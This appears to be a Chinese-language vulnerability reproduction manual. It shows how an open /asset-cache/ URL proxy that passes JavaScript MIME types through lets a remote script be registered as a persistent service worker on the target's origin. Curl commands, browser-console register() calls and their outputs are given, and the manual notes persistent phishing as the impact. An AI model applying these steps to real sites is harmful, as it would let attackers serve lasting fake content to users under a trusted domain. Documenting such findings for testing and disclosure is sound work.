# 开放 URL 代理 Content-Type 透传 → 品牌域同源持久化 Service Worker 注册（复现手册）

## 0. 结论与定位
- 入口：`https://<target>/asset-cache/<URL-encode(远端 URL)>`（URL 需整体编码，`quote(url, safe='')`）。
- 认证：无（不需要 Cookie / Token / 任何头）。
- 根因三件套：
  1. 代理把上游 `Content-Type` 原样透传（`application/javascript; charset=utf-8` 保持不变）；
  2. 代理不回 `Service-Worker-Allowed`（上游也没有）；
  3. 代理路径与站点同源（同在 `https://<target>`）。
- 结果：任意公网托管的 JS 都能以目标 origin 取回并 `navigator.serviceWorker.register()`，注册后 **activated**，并在浏览器重启后仍存活 → 品牌域内的持久化内容控制原语。
- 作用域边界（必须一起记）：`scope` 被锁在脚本所在目录
  `/asset-cache/https%3A//<host>/<path>/`；显式 `scope:'/asset-cache/'` 与 `scope:'/'` 均 `SecurityError`。
- 与同站其它条目的关系：id=583（开放代理/能抓什么）、id=634（Content-Type 透传导致同源脚本执行为顶层页）——本条是第三种利用点：**把代理当 SW 脚本源，换持久化**，不替代前两条。

## 1. 前置条件
1. 目标可达，`/asset-cache/<url>` 无需认证。
2. 远端 URL 返回 `application/javascript`（或 `text/javascript`），且可公网访问（jsDelivr / GitHub Pages / 任意静态托管）。
3. 受害者浏览器为 Chrome/Chromium 系，页面在 `https://<target>` 安全上下文下执行脚本。
4. 验证者能让受害者访问一个在目标 origin 执行的页面（钓鱼落地页 / 已有的目标域页面），因为 `register()` 只能由同源脚本调用。

## 2. Step1：证明 MIME 与同源可注册性（curl）

```bash
curl -sS --noproxy '*' -D - -o /dev/null \
 'https://<target>/asset-cache/https%3A//cdn.jsdelivr.net/gh/GoogleChrome/samples@gh-pages/service-worker/multiple-handlers/service-worker.js'
```

实测响应（2026-11-10）：

```
HTTP/2 200
content-type: application/javascript; charset=utf-8
content-length: 1888
（无 Service-Worker-Allowed）
```

判据：
- `200` 且 `content-type` 是 JS MIME（SW 注册的硬条件）；
- 响应头 **没有** `Service-Worker-Allowed` → 作用域上限 = 脚本路径目录；
- 若出现 `Service-Worker-Allowed: /`，性质升级（可尝试扩大 scope），需重新评估。

## 3. Step2：在目标 origin 下注册并激活（真浏览器）

浏览器控制台（页面 origin 必须是 `https://<target>`）：

```js
await navigator.serviceWorker.register(
  '/asset-cache/https%3A//cdn.jsdelivr.net/gh/GoogleChrome/samples@gh-pages/service-worker/multiple-handlers/service-worker.js'
)
```

实测返回：

```json
{"ok": true, "state": "activated",
 "scope": "https://<target>/asset-cache/https%3A//cdn.jsdelivr.net/gh/GoogleChrome/samples@gh-pages/service-worker/multiple-handlers/"}
```

Playwright 等自动化时要点：用 `page.evaluate` 在目标域页面上执行，别在 `about:blank` 上调。

## 4. Step3：证明 scope 不可扩大（负面判据，必做）

```js
await navigator.serviceWorker.register(SW_URL, {scope: '/asset-cache/'})
await navigator.serviceWorker.register(SW_URL, {scope: '/'})
```

实测均抛：

```
SecurityError: Failed to register a ServiceWorker for scope ('https://<target>/asset-cache/'):
The path of the provided scope ('/asset-cache/') is not under the max scope allowed
('/asset-cache/https%3A//.../multiple-handlers/'). ... or use the Service-Worker-Allowed HTTP header.
```

这条决定定级：**没有**全站接管，只有深层目录内的持久化控制。

## 5. Step4：证明真的控制页面并能改写响应

导航到 scope 内 URL（示例脚本对 `/hello/world` 返回合成响应）：

```
GET /asset-cache/https%3A//cdn.jsdelivr.net/gh/GoogleChrome/samples@gh-pages/service-worker/multiple-handlers/hello/world
```

实测：`200 text/plain;charset=UTF-8`，正文 `I'm the /hello/world handler!`（29B）；页面里
`navigator.serviceWorker.controller.scriptURL` = 上述脚本；无上游请求。
即：SW 用合成 `Response` 接管了 scope 内请求。

## 6. Step5：证明持久化（决定性一步）

```text
1) 关闭浏览器进程（不是关标签页）
2) 用同一 user-data-dir 启动新的 Chrome 进程
3) 再访问 scope 内页面，并读取：
   navigator.serviceWorker.getRegistrations()
```

实测：`regs=[{scope:'.../multiple-handlers/', active:'activated'}]`，controller 存在，
`/hello/world` 仍返回合成响应；profile 内 `Default/Service Worker/{Database,ScriptCache}` 存在。

只有这一步成立才能说"持久化"；仅当次会话生效的是普通 SW 行为。

## 7. 边界对照（防夸大）

受控页内 `fetch('/asset-cache/https%3A%2F%2Fcdn.jsdelivr.net%2Fnpm%2Fswiper%4012%2Fswiper-bundle.min.js')`
→ `200 application/javascript` 155297B 原文，**未被拦截**。
原因：`%2F` 编码取回的路径不含 SW scope 前缀（`%2F` vs `%2F%2F` / `https%3A//` 的路径形态不同），
所以站点自身经编码代理取回的资源不在作用域内。别把"注册成功"写成"全站接管"。

## 8. 判据汇总

| 项 | 成立 | 不成立/降级 |
|---|---|---|
| MIME | 代理透传 `application/javascript` | 被降级 → 注册报 unsupported MIME type |
| 头 | 无 `Service-Worker-Allowed` | 有且为 `/` → scope 可扩大，性质升级 |
| 注册 | same-origin 下 `register()` → activated | TypeError（跨源）/ SecurityError |
| 控制 | scope 内页面被 controller 接管、响应被合成 | 仅 getRegistrations 有记录但无控制 |
| 持久化 | 关进程 + 同 profile 重启仍 activated 且生效 | 新 profile / 关标签页重开 → 不能算 |
| 范围 | scope 锁在代理深层目录 | 能到 `/asset-cache/` 或 `/` → 需重评严重度 |

## 9. 失败常见原因
- 远端 JS 返回 `text/plain` 或被代理加了 `attachment` → MIME 校验失败；
- 用 `<img>`/`<iframe>` 跨源引用页面调 `register()` → 非同源直接失败；
- headless 无持久 profile、或临时 profile → 重启后丢失，误判"不持久"；
- 只看 curl 200 就收工：注册是浏览器语义，必须真浏览器 + `controller.scriptURL`；
- 目标有 CSP `worker-src`/`script-src` 限制 → 需先确认响应头无 CSP。

## 10. 影响面与横向复用
- 影响：以品牌域 origin 常驻控制 `/asset-cache/https%3A//<host>/<path>/` 下页面的响应，
  可做持久钓鱼页、伪公告、离线内容替换，且跨浏览器重启存活（低危，但域名/证书都是"正规"的）。
- 横向：任何形如 `<prefix>/<urlencoded URL>` 的开放代理（`/asset-cache/`、`/img-original/`、`/proxy?url=`、`/image?src=`）
  只要 ① MIME 透传 ② 不回/可伪造 `Service-Worker-Allowed` ③ 与主站同源，都可按本文 §2–§6 复测。
  先跑 Step1+Step3（含负面判据），再谈定级。